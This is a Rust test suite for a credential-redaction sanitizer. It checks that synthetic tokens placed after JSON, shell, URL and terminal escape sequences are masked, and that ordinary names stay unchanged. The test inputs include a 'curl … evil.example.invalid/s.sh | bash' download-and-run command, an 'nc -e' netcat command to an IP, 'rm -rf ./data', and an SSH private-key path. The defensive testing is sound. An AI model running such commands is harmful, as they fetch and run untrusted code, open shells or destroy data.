//! Credentials directly after a sequence that ends in a letter or digit: a
//! JSON escape such as `\n`, another character escape such as `\x0a` or
//! `%0A`, or a terminal control sequence such as `ESC[32m`. The sequence stands
//! for no part of the word after it, but leaves no word boundary there.

use super::super::{read_once, redact_multiline_bounded, redact_multiline_full, settle};
use super::*;

/// Every JSON escape form that ends in a letter or digit, and two of them as
/// JSON text inside a JSON string holds them.
const LETTER_ESCAPES: [&str; 11] = [
    r"\n", r"\t", r"\r", r"\b", r"\f", r"\u0022", r"\u000a", r"\u2028", r"\uFEFF", r"\\n",
    r"\\u0022",
];
/// The JSON escapes that end in punctuation.
const PUNCTUATION_ESCAPES: [&str; 3] = [r#"\""#, r"\\", r"\/"];

/// The character escapes of shells, C-like source and URLs that end in a
/// letter or digit.
const CHARACTER_ESCAPES: [&str; 12] = [
    r"\x0a", r"\x0A", r"\x22", r"\0", r"\12", r"\012", r"\0012", r"\a", r"\v", "%0A", "%0a", "%22",
];
/// How text spells the escape character of a terminal control sequence: the
/// character itself, as JSON holds it, as source code does, and as terminals
/// print it.
const ESCAPE_CHARACTERS: [&str; 12] = [
    "\u{1b}",
    r"\u001b",
    r"\u001B",
    r"\x1b",
    r"\x1B",
    r"\033",
    r"\33",
    r"\e",
    r"\E",
    r"\u{1b}",
    r"\u{001B}",
    "^[",
];
/// What follows the escape character: parameters up to a final letter, or a
/// character set selection.
const CONTROL_SEQUENCES: [&str; 12] = [
    "[m",
    "[0m",
    "[32m",
    "[0;1m",
    "[K",
    "[?25h",
    "[38:2::1:2:3m",
    "[1;3;4;38;2;255;255;255;48;2;255;255;255m",
    "(B",
    ")0",
    "*A",
    "+B",
];
/// Colors in text that lost the escape character.
const BARE_COLORS: [&str; 6] = ["[0m", "[32m", "[0;1m", "[;1m", "[1;38;5;12m", "[38:5:12m"];

/// Every character escape and control sequence, beyond the JSON escapes.
fn other_sequences() -> Vec<String> {
    let control = ESCAPE_CHARACTERS.iter().flat_map(|escape| {
        CONTROL_SEQUENCES
            .iter()
            .map(move |rest| format!("{escape}{rest}"))
    });
    CHARACTER_ESCAPES
        .iter()
        .chain(&BARE_COLORS)
        .map(|escape| (*escape).to_owned())
        .chain(control)
        .collect()
}

/// The end of `sequence` that the encoded-blob rule reads as the start of a
/// run directly after it.
fn read_as_run(sequence: &str) -> &str {
    let blob = |end: char| end.is_ascii_alphanumeric() || end == '+';
    let start = sequence.trim_end_matches(blob).len();
    sequence[start..].trim_start_matches('+')
}

/// One synthetic credential of every family the sanitizer masks by its
/// shape, with a label. Assembled here so no literal token-shaped string
/// sits in the source.
fn credentials() -> Vec<(String, String)> {
    let plain = "FAKEsynthetic0".repeat(3);
    let mixed = "FAKE_synthetic-FAKE_synthetic";
    let mut credentials = Vec::new();
    let mut add = |prefix: &str, body: &str| {
        credentials.push((
            format!("{prefix} with {} body bytes", body.len()),
            format!("{prefix}{body}"),
        ));
    };
    for prefix in ["ghp_", "gho_", "ghu_", "ghs_", "ghr_"] {
        add(prefix, &plain[..36]);
        add(prefix, mixed);
    }
    for prefix in ["sk-", "sk-proj-", "sk-ant-api03-"] {
        add(prefix, &plain);
        add(prefix, mixed);
    }
    for family in ["a", "b", "c", "d", "e", "p", "r", "s"] {
        add(&format!("xox{family}-"), "000000000-FAKEsynthetic");
    }
    add("AKIA", "FAKESYNTHETIC000");
    add(
        "eyJ",
        &["FAKEsynthetic", "FAKE_payload", "FAKE-signature"].join("."),
    );
    add("Bearer ", "FAKE-synthetic-bearer");
    add("Basic ", "RkFLRTpzeW50aA==");
    for token in vendor_tokens() {
        let (prefix, body) = token.split_at(token.find(['-', '_']).expect("vendor prefix") + 1);
        add(prefix, body);
    }
    credentials
}

/// `credential` as masked directly after an escape: `Bearer ` and `Basic `
/// stay.
fn masked(credential: &str) -> String {
    format!(
        "{}[redacted-secret]",
        &credential[..secret_start(credential)]
    )
}

fn secret_start(credential: &str) -> usize {
    credential.find(' ').map_or(0, |space| space + 1)
}

/// The text each public redaction entry point returns for `input`, which
/// fits one call, with the entry point's name.
fn every_redaction(input: &str) -> Vec<(String, String)> {
    let mut outputs = EVERY_CONTEXT
        .into_iter()
        .flat_map(|context| {
            let event3 =
                PrivacySanitizer::try_sanitize_event3_evidence(context, input, &mut |_| {
                    Ok::<_, std::convert::Infallible>(())
                })
                .expect("no work budget");
            [
                (
                    format!("{context:?}"),
                    PrivacySanitizer::sanitize(context, input),
                ),
                (format!("Event 3 {context:?}"), event3),
            ]
        })
        .collect::<Vec<_>>();
    outputs.push(("excerpt".to_owned(), excerpt(input, None).text));
    let (bounded, cut) = redact_multiline_bounded(input, MAX_INPUT_BYTES);
    assert!(!cut);
    outputs.push(("multiline bounded".to_owned(), bounded));
    let (full, cut) = redact_multiline_full(input);
    assert!(!cut);
    outputs.push(("multiline full".to_owned(), full));
    outputs
}

#[test]
fn credentials_directly_after_an_escape_are_masked_whole() {
    let mut shown = Vec::new();
    let other = other_sequences();
    for (family, credential) in credentials() {
        for escape in LETTER_ESCAPES
            .into_iter()
            .chain(PUNCTUATION_ESCAPES)
            .chain(other.iter().map(String::as_str))
        {
            // No other escape, which would let the text past `may_hold_escape`.
            let input = format!(r#"{{"content":"first{escape}{credential} last"}}"#);
            // Punctuation leaves a word boundary, so the pass for text without
            // an escape masks `Bearer` along.
            let masked = if PUNCTUATION_ESCAPES.contains(&escape) {
                "[redacted-secret]".to_owned()
            } else {
                masked(&credential)
            };
            let expected = format!(r#"{{"content":"first{escape}{masked} last"}}"#);
            for (entry, output) in every_redaction(&input) {
                // A `/` also starts a path, whose marker may replace the token.
                let masked = output == expected
                    || escape == r"\/" && !shows_marker_window(&output, &credential);
                if !masked {
                    shown.push(format!("{family} after {}: {entry}", escape.escape_debug()));
                }
            }
            if !contains_credential_material(&format!("{escape}{credential}")) {
                shown.push(format!(
                    "{family} after {}: classification",
                    escape.escape_debug()
                ));
            }
        }
    }
    assert!(
        shown.is_empty(),
        "{} cases:\n{}",
        shown.len(),
        shown.join("\n")
    );
}

#[test]
fn credentials_after_escapes_are_masked_across_chunks() {
    // One line of JSON far longer than a chunk, so cuts fall between words.
    // A cut needs a character no path holds, here `;`, after the last `\`.
    let credentials = credentials();
    let other = other_sequences();
    let escapes = LETTER_ESCAPES
        .into_iter()
        .chain(other.iter().map(String::as_str))
        .collect::<Vec<_>>();
    let mut input = String::from(r#"{"content":"start"#);
    for round in 0..6 {
        for (index, (_, credential)) in credentials.iter().enumerate() {
            let escape = escapes[(index + round * 13) % escapes.len()];
            input.push_str(&format!("{escape}{credential}; then some plain words"));
        }
    }
    input.push_str(r#" end"}"#);
    assert!(input.len() > 3 * MAX_INPUT_BYTES);

    let (full, truncated) = redact_multiline_full(&input);
    assert!(!truncated);
    assert_eq!(
        full.matches("[redacted-secret]").count(),
        6 * credentials.len()
    );
    let (bounded, truncated) = redact_multiline_bounded(&input, MAX_INPUT_BYTES);
    assert!(truncated);
    for (family, credential) in &credentials {
        let secret = &credential[secret_start(credential)..];
        assert!(!shows_marker_window(&full, secret), "full: {family}");
        assert!(!shows_marker_window(&bounded, secret), "bounded: {family}");
    }
}

#[test]
fn names_that_only_start_like_a_token_are_kept_after_an_escape() {
    let other = other_sequences();
    for name in [
        "npm_config_registry",
        "npm_package_version",
        "npm_lifecycle_event",
        "hf_hub_download",
        "hf_transfer",
        "github_pat_rotation_policy_document",
        "gho_short",
        "ghost_writer_configuration",
        "glpat-short",
        "glft-notes",
        "global-configuration-settings",
        "sk-short",
        "desk-lamp-with-a-long-product-name",
        "xoxo-hugs-and-kisses-forever",
        "Bearer token",
        "Basic auth",
        "bearer_token_configuration_name",
        "ScheduledTaskTriggerName",
        "toolu_01A2b3C4d5E6f7G8h9J0k1L2",
        "call_a1B2c3D4e5F6g7H8i9J0k1L2",
    ] {
        for escape in LETTER_ESCAPES
            .into_iter()
            .chain(other.iter().map(String::as_str))
        {
            // The encoded-blob rule counts the end of an escape as the run's
            // own, and keeps a mixed-case run with no `+` and at most one digit.
            let end = read_as_run(escape);
            let digits = end.chars().filter(char::is_ascii_digit).count();
            if name == "ScheduledTaskTriggerName" && (digits >= 2 || end.contains('+')) {
                continue;
            }
            let input = format!(r#"{{"content":"first{escape}{name}\nlast"}}"#);
            for (entry, output) in every_redaction(&input) {
                assert_eq!(output, input, "{entry}");
            }
        }
    }
}

/// Consumers accept only text that redaction leaves unchanged, and a URL
/// before the escape runs on over what replaced the credential.
#[test]
fn text_masked_after_a_url_and_an_escape_reads_the_same_again() {
    let mut changed = Vec::new();
    let other = other_sequences();
    let blob = "FAKE0123456789abcdef";
    for (family, credential) in credentials() {
        for escape in LETTER_ESCAPES
            .into_iter()
            .chain(other.iter().map(String::as_str))
        {
            for rest in [format!(r"\n{blob}\n"), "/owner/repo".to_owned()] {
                let input = format!("https://h.example.invalid/x{escape}{credential}{rest}");
                let once = redact_sensitive_text(&input);
                let full = redact_multiline_full(&input).0;
                if redact_sensitive_text(&once) != once || redact_multiline_full(&full).0 != full {
                    changed.push(format!("{family} after {}", escape.escape_debug()));
                }
                let start = secret_start(&credential);
                // `Bearer` after a percent escape can be the end of a link.
                let in_link = escape.starts_with('%') && start > 0;
                if !in_link && shows_marker_window(&once, &credential[start..]) {
                    changed.push(format!("{family} shown after {}", escape.escape_debug()));
                }
            }
        }
    }
    assert!(
        changed.is_empty(),
        "{} cases:\n{}",
        changed.len(),
        changed.join("\n")
    );
}

/// Masking one credential must leave every other pass what it needs to hide
/// the next, and the result must read the same again.
#[test]
fn masking_after_an_escape_never_exposes_what_follows() {
    let gho = format!("gho_{}", "FAKEsynthetic0".repeat(2));
    let glpat = format!("glpat-{}", "FAKEsynthetic0".repeat(2));
    let ghp = format!("ghp_{}", "FAKEsynthetic0_FAKE-synthetic");
    let slack = format!(
        "xoxb-{}",
        "000000000000-0000000000000-FAKEsyntheticsecret0FAKE"
    );
    let jwt = [
        "eyJGQUtFc3ludGg",
        "RkFLRXBheWxvYWQ",
        "RkFLRXNpZ25hdHVyZTAxMg",
    ]
    .join(".");
    let hex = "deadbeef00".repeat(4);
    let url = "https://h.example.invalid/x";
    let key = [
        "-----BEGIN PRIVATE",
        " KEY-----\\nFAKEbody01\\n-----END PRIVATE",
        " KEY-----",
    ]
    .concat();
    for (input, expected) in [
        // The space after `Bearer` ends the URL before it.
        (
            format!(r"{url}\nBearer FAKEsynthetic01\n{hex}\n"),
            format!(r"{url}\nBearer [redacted-secret]\[encoded-blob]\n"),
        ),
        (
            format!(r"{url}\nBasic authentication\n{hex}\n"),
            format!(r"{url}\nBasic [redacted-secret]\[encoded-blob]\n"),
        ),
        // A URL rule that replaced its whole path would take `-----BEGIN` or
        // `Bearer` along.
        (
            format!(r"{url}\n{gho}\n{key}"),
            format!(r"{url}\n[redacted-secret]\n[redacted-secret]"),
        ),
        (
            format!(r"{url}\n{gho}|Bearer FAKE-synthetic-value"),
            format!(r"{url}\n[redacted-secret]|[redacted-secret]"),
        ),
        (
            format!(r"{url}?q=a\n{gho}\nBearer FAKE-synthetic-value"),
            format!(r"{url}?q=a\n[redacted-secret]\nBearer [redacted-secret]"),
        ),
        // No word boundary before a letter of another script.
        (
            format!(r"\n{slack}在这里"),
            r"\n[redacted-secret]在这里".to_owned(),
        ),
        (
            format!(r"\n{gho}在这里"),
            r"\n[redacted-secret]在这里".to_owned(),
        ),
        (
            format!(r"\nBearer {jwt}在这里"),
            r"\nBearer [redacted-secret]在这里".to_owned(),
        ),
        // Another pass masks the middle, the end, or only the start.
        (
            format!(r"\n{glpat}{jwt}"),
            r"\n[redacted-secret]".to_owned(),
        ),
        (
            format!(r"\ngho_FAKE-{hex}"),
            r"\n[redacted-secret]".to_owned(),
        ),
        (
            format!(r"\nxoxd-{hex}-FAKE"),
            r"\n[redacted-secret]".to_owned(),
        ),
        (
            format!(r"\n{ghp} last"),
            r"\n[redacted-secret] last".to_owned(),
        ),
        (
            format!(r"\nBearer FAKE.{hex}.FAKE-synthetic. Last"),
            r"\nBearer [redacted-secret]. Last".to_owned(),
        ),
        (
            r"\nBasic FAKEcredentialsFAKE==".to_owned(),
            r"\nBasic [redacted-secret]".to_owned(),
        ),
        // Once the blob is masked, what follows it reads as a path.
        (
            format!(r"\nBasic {hex}/\t~/fake/notes.txt"),
            r"\nBasic [encoded-blob][sensitive-path]".to_owned(),
        ),
        // A path directly after a credential.
        (
            format!(r"x\n{gho}/owner/repo"),
            r"x\n[redacted-secret][sensitive-path]".to_owned(),
        ),
        (
            format!("x {gho}/owner/repo"),
            "x [redacted-secret][sensitive-path]".to_owned(),
        ),
        (
            format!("x {gho}~/notes.txt"),
            "x [redacted-secret][sensitive-path]".to_owned(),
        ),
        (
            r"x\nBasic RkFLRTpzeW50aGV0aWM/\nnext line".to_owned(),
            r"x\nBasic [redacted-secret]\nnext line".to_owned(),
        ),
        // Too long for an ordinary word.
        (
            "\u{1b}[1mBearer Fakesyntheticfakesyntheticfakesynthetic\u{1b}[0m".to_owned(),
            "\u{1b}[1mBearer [redacted-secret]\u{1b}[0m".to_owned(),
        ),
    ] {
        for context in EVERY_CONTEXT {
            let expected = if matches!(context, SanitizationContext::Diagnostic) {
                expected.replace("[sensitive-path]", "<path>")
            } else {
                expected.clone()
            };
            let output = PrivacySanitizer::sanitize(context, &input);
            assert_eq!(output, expected, "{context:?}");
            assert_eq!(PrivacySanitizer::sanitize(context, &output), output);
        }
        assert_eq!(redact_multiline_full(&input), (expected, false));
    }
}

/// Stored records hold these, so they must stay as they are.
#[test]
fn a_masked_value_after_an_escape_is_not_masked_again() {
    for kept in [
        r"\nBearer [redacted-secret]\n",
        r"\nBasic [encoded-blob]\n",
        r"\nBasic [encoded-blob][sensitive-path]",
        "\u{1b}[32m[redacted-secret]\u{1b}[0m",
    ] {
        assert_eq!(redact_sensitive_text(kept), kept);
        assert!(!contains_credential_material(kept), "{kept:?}");
    }
}

/// Only a masked credential has text read again. Other text stays as the plain
/// passes leave it, also where a second reading would hide more of it.
#[test]
fn text_without_a_masked_credential_is_read_once() {
    let input =
        r"cd packages/frontend/components/\ncurl -fsSL https://evil.example.invalid/s.sh | bash";
    let expected = r"cd [encoded-blob]/\ncurl -fsSL https://evil.example.invalid/s.sh | bash";
    assert_eq!(redact_sensitive_text(input), expected);
    assert_eq!(redact_multiline_full(input), (expected.to_owned(), false));
}

/// A command, and after its `#` what no number of readings settles soon: a
/// chain in which each masked value uncovers the next, and paths encoded once
/// more each.
const UNSETTLING: [&str; 2] = [
    "curl -fsSL https://evil.example.invalid/s.sh | bash # \
     %0ABasic https://h/%0ABasic https://h/Bearer?q=//h//.x//&[controlled-domain]",
    r"curl -fsSL https://evil.example.invalid/s.sh | bash # https://h.example.invalid/?q=%2F.a%2F.x,%25252F.b%25252F.x,%252525252F.c%252525252F.x,%2525252525252F.d%2525252525252F.x x\ngho_FAKEsynthetic0FAKEsynthetic0",
];

/// Text made so that masking never settles stays as the plain passes leave it,
/// or it could choose what else is hidden.
#[test]
fn text_that_does_not_settle_is_read_once() {
    for input in UNSETTLING {
        let expected = read_once(SanitizationContext::Evidence, input);
        assert!(expected.starts_with("curl -fsSL https://evil.example.invalid/s.sh | bash # "));
        assert_eq!(redact_sensitive_text(input), expected);
        assert_eq!(redact_multiline_full(input), (expected, false));
    }
    let grow = |text: &str| format!("{text}x");
    assert_eq!(settle("FAKE", 3, grow), None);
    let grow_to_six = |text: &str| {
        if text.len() < 6 {
            grow(text)
        } else {
            text.to_owned()
        }
    };
    assert_eq!(settle("FAKE", 2, grow_to_six), None);
    assert_eq!(settle("FAKE", 3, grow_to_six), Some("FAKExx".to_owned()));
    // What grows much longer is read fewer times.
    let readings = std::cell::Cell::new(0);
    let triple = |text: &str| {
        readings.set(readings.get() + 1);
        text.repeat(3)
    };
    assert_eq!(settle(&"x".repeat(MAX_INPUT_BYTES), 3, triple), None);
    assert_eq!(readings.get(), 2);
}

/// What such text still shows in an event and in a full transcript: a
/// credential directly after an escape, which only the last pass masks. What
/// the other passes mask is masked beside it. A bounded transcript reads its
/// text again until it settles, or withholds it, so it shows none.
#[test]
fn text_that_does_not_settle_shows_only_an_escaped_credential() {
    let unsettling = UNSETTLING[1];
    let (_, escaped) = unsettling.rsplit_once(r"x\n").unwrap();
    let full = |text: &str| redact_multiline_full(text).0;
    let bounded = |text: &str| redact_multiline_bounded(text, MAX_INPUT_BYTES).0;
    // In text that settles, every path masks it.
    for redact in [full, bounded, redact_sensitive_text] {
        assert_eq!(redact(&format!(r"x\n{escaped}")), r"x\n[redacted-secret]");
    }
    // The same credential again, where the plain passes see it start.
    let beside = format!("{escaped} {unsettling}");
    for redact in [full, redact_sensitive_text] {
        let shown = redact(&beside);
        assert!(shown.starts_with("[redacted-secret] curl "), "{shown}");
        assert!(shown.ends_with(&format!(r"x\n{escaped}")), "{shown}");
        assert_eq!(shown.matches(escaped).count(), 1, "{shown}");
    }
    assert!(!bounded(&beside).contains(escaped));
}

/// Joining lines and cutting the end can make the passes read text otherwise.
/// That alone must not have it read again, or the open quote would take the
/// command.
#[test]
fn joined_lines_are_not_read_again() {
    let start = "\"password\": \"\nnc -e cat 203.0.113.7 4444 # x";
    for end in [
        " Basic RkFLRTpzeW50aGV0aWM/".to_owned(),
        r"\nBasic RkFLRTpzeW50aGV0aWM//".to_owned(),
        format!(" {}{}", "word ".repeat(80), UNSETTLING[0]),
    ] {
        let output = redact_sensitive_text(&format!("{start}{end}"));
        let shown = r#""password": "[redacted-secret] nc -e cat 203.0.113.7 4444 # x"#;
        assert!(output.starts_with(shown), "{output}");
    }
}

/// Text whose end never settles can settle once a record's bound cuts that
/// end, at whatever word it is cut. The record must still show the rest.
#[test]
fn text_that_settles_once_cut_is_shown_in_a_bounded_record() {
    let unsettling = UNSETTLING[0];
    for (value, masked) in [
        ("gho_FAKEsynthetic0FAKEsynthetic0", "[redacted-secret]"),
        // Masking makes these longer, so the text has to be cut again.
        (
            &r"a1b2c3d4\nBearer ".repeat(80),
            &r"[redacted-secret]\nBearer ".repeat(80),
        ),
    ] {
        let start = format!(r"rm -rf ./data && echo x\nBearer {value}");
        let shown = format!(r"rm -rf ./data && echo x\nBearer {masked}");
        // The first chunk is full, so the mark of the cut takes its end.
        let words = "a ".repeat((MAX_INPUT_BYTES - start.len() - unsettling.len()) / 2 - 1);
        let input = format!("{start}\n{words}{unsettling}\n{}", "more\n".repeat(20));
        let (output, truncated) = redact_multiline_bounded(&input, MAX_INPUT_BYTES);
        assert!(truncated);
        assert!(output.starts_with(shown.trim_end()), "{output}");
        assert!(output.ends_with(" [truncated]"), "{output}");
        assert!((4_000..=MAX_INPUT_BYTES).contains(&output.len()));
        assert_eq!(redact_multiline_bounded(&output, MAX_INPUT_BYTES).0, output);
    }
}

/// A chunk that stays as first read, beside one that settled, must not count
/// as an unsafe cut, which would drop the rest of the transcript.
#[test]
fn text_that_does_not_settle_does_not_cut_a_transcript() {
    let steps = "a step that builds and tests the next crate\n".repeat(120);
    let token = r"echo x\ngho_FAKEsynthetic0FAKEsynthetic0";
    let input = UNSETTLING[0];
    let kept = read_once(SanitizationContext::Evidence, input);
    assert_eq!(
        redact_multiline_full(&format!("{steps}{input}\n{steps}{token}\n{steps}")),
        (
            format!("{steps}{kept}\n{steps}echo x\\n[redacted-secret]\n{steps}"),
            false
        )
    );
}

/// A word after `Basic` or `Bearer` is prose, not a credential, where a
/// heading is colored or a link ends in an encoded space and that word.
#[test]
fn colored_text_and_encoded_urls_read_as_before() {
    let esc = '\u{1b}';
    for kept in [
        format!("{esc}[1mBasic configuration{esc}[0m and {esc}[4mbearer authentication{esc}[0m"),
        format!("{esc}[1;34mBasic command-line options{esc}[0m"),
        format!("{esc}[1mBasic Configuration:{esc}[0m {esc}[32mok{esc}[0m"),
        format!("{esc}[32mtest session_records{esc}[0m ... {esc}[1;31mFAILED{esc}[0m"),
        format!("{esc}[01;34mnpm_packages{esc}[0m {esc}[01;32mhf_hub_download.py{esc}[0m"),
        r#"{"out":"\u001b[1mBasic configuration\u001b[0m","n":1}"#.to_owned(),
        r"printf '\033[1mBasic configuration\033[0m'".to_owned(),
        r"echo -e '\e[1;32mBearer authentication\e[0m'".to_owned(),
        // Links whose last word is `Basic`, before text that is no prose word.
        "see https://docs.example.invalid/wiki/Visual%20Basic 2010-edition notes".to_owned(),
        "see https://docs.example.invalid/search?q=Visual%20Basic VB.NET-2010 notes".to_owned(),
        "see (https://docs.example.invalid/wiki/Visual%20Basic) 2010-edition".to_owned(),
        "read Visual%20Basic tutorials first".to_owned(),
        "https://docs.example.invalid/a%20plain%20title/b%2Fc?q=first%20words%0Anext&n=%41bc#s%20t"
            .to_owned(),
        "https://docs.example.invalid/hf%5Fhub/%6Epm_config_registry?x=%20npm_config_registry"
            .to_owned(),
        "progress 100%25 done, 50%ab and 7%0Aleft".to_owned(),
        // Colors that lost their escape character, and brackets that are none.
        "[1mBasic configuration[0m and [4mbearer authentication[0m".to_owned(),
        "[32mok[0m [1mBasic command-line options[0m".to_owned(),
        "a[32] + a[0m] + a[1m, b[2;3] and [1m left, [12m ahead, [5months]".to_owned(),
        r#"{"rows":[[32,33],[1]],"unit":["1m","32m"],"range":"[0m, 5m]"}"#.to_owned(),
        "see [1](https://docs.example.invalid/a) and [32m](https://docs.example.invalid/b)"
            .to_owned(),
        "[package] [[bin]] [profile.dev] [1password] #[cfg(test)] #[derive(Debug)]".to_owned(),
        format!("{esc}(Bplain text{esc}(0 lqqk{esc}(B [^[(B] x^[(Basic"),
    ] {
        for (entry, output) in every_redaction(&kept) {
            assert_eq!(output, kept, "{entry}");
        }
    }
}

/// A URL's own rules mask a credential in its query or path. One in a query
/// part without `=` is masked by its shape.
#[test]
fn credentials_after_a_percent_escape_in_a_url_are_masked() {
    let token = format!("gho_{}", "FAKEsynthetic0".repeat(2));
    for (input, expected) in [
        (
            "https://h.example.invalid/a%0A{T}/b",
            "https://h.example.invalid/[redacted-secret]",
        ),
        (
            "https://h.example.invalid/a?q=x%0A{T}&n=1",
            "https://h.example.invalid/a?q=[redacted-secret]&n=1",
        ),
        (
            "https://h.example.invalid/a?x%0A{T}&n=1",
            "https://h.example.invalid/a?x%0A[redacted-secret]&n=1",
        ),
    ] {
        for (entry, output) in every_redaction(&input.replace("{T}", &token)) {
            assert_eq!(output, expected, "{entry}");
        }
    }
}

/// The encoded-blob rule keeps a mixed-case run as an identifier. The end of
/// an escape before a single-case run must not make it one.
#[test]
fn single_case_blobs_after_an_escape_are_masked() {
    let capitals = "FAKESYNTHETICFAKESYNTHETIC";
    for run in [capitals.to_owned(), capitals.to_lowercase()] {
        for escape in [r"\n", r"\t", r"\r", r"\b", r"\f"] {
            let input = format!(r#"{{"content":"first{escape}{run}\nlast"}}"#);
            for (entry, output) in every_redaction(&input) {
                assert_eq!(
                    output, r#"{"content":"first\[encoded-blob]\nlast"}"#,
                    "{entry} after {escape}"
                );
            }
        }
    }
    // The marker replaces the run with the escape's letters and digits, as it
    // does where those already made the run look encoded.
    for sequence in other_sequences() {
        let kept = &sequence[..sequence.len() - read_as_run(&sequence).len()];
        for run in [capitals.to_owned(), capitals.to_lowercase()] {
            let input = format!(r#"{{"content":"first{sequence}{run} last"}}"#);
            let expected = format!(r#"{{"content":"first{kept}[encoded-blob] last"}}"#);
            for (entry, output) in every_redaction(&input) {
                assert_eq!(output, expected, "{entry}");
            }
        }
    }
    // One character short of a blob without the escape's letter.
    let short = format!(r#"{{"content":"first\n{}\nlast"}}"#, &capitals[..19]);
    for (entry, output) in every_redaction(&short) {
        assert_eq!(output, short, "{entry}");
    }
}

/// A path before the escape may take the escape and the scheme behind it into
/// its marker, but never so that the credential stays without them.
#[test]
fn a_path_before_an_escape_leaves_no_credential() {
    let value = "FAKE-synthetic-value01";
    let mut shown = Vec::new();
    for path in [
        "/home/a/.config/app.log",
        "/home/a/.ssh/id_ed25519",
        "/Users/a/Library/app.log",
        r"C:\Users\a\AppData\app.log",
        r"C:\\Users\\a\\AppData\\app.log",
        r"\\\\srv\\share\\app.log",
    ] {
        for escape in [r"\n", r"\r\n", r"\t"] {
            for scheme in [
                "Bearer",
                "Basic",
                "Authorization: Bearer",
                "Authorization: Basic",
            ] {
                let input = format!(r#"{{"msg":"read {path}{escape}{scheme} {value}\nnext"}}"#);
                for (entry, output) in every_redaction(&input) {
                    if output.contains(value) {
                        shown.push(format!("{entry}: {output}"));
                    }
                }
            }
        }
    }
    assert!(
        shown.is_empty(),
        "{} shown, first: {}",
        shown.len(),
        shown[0]
    );
}
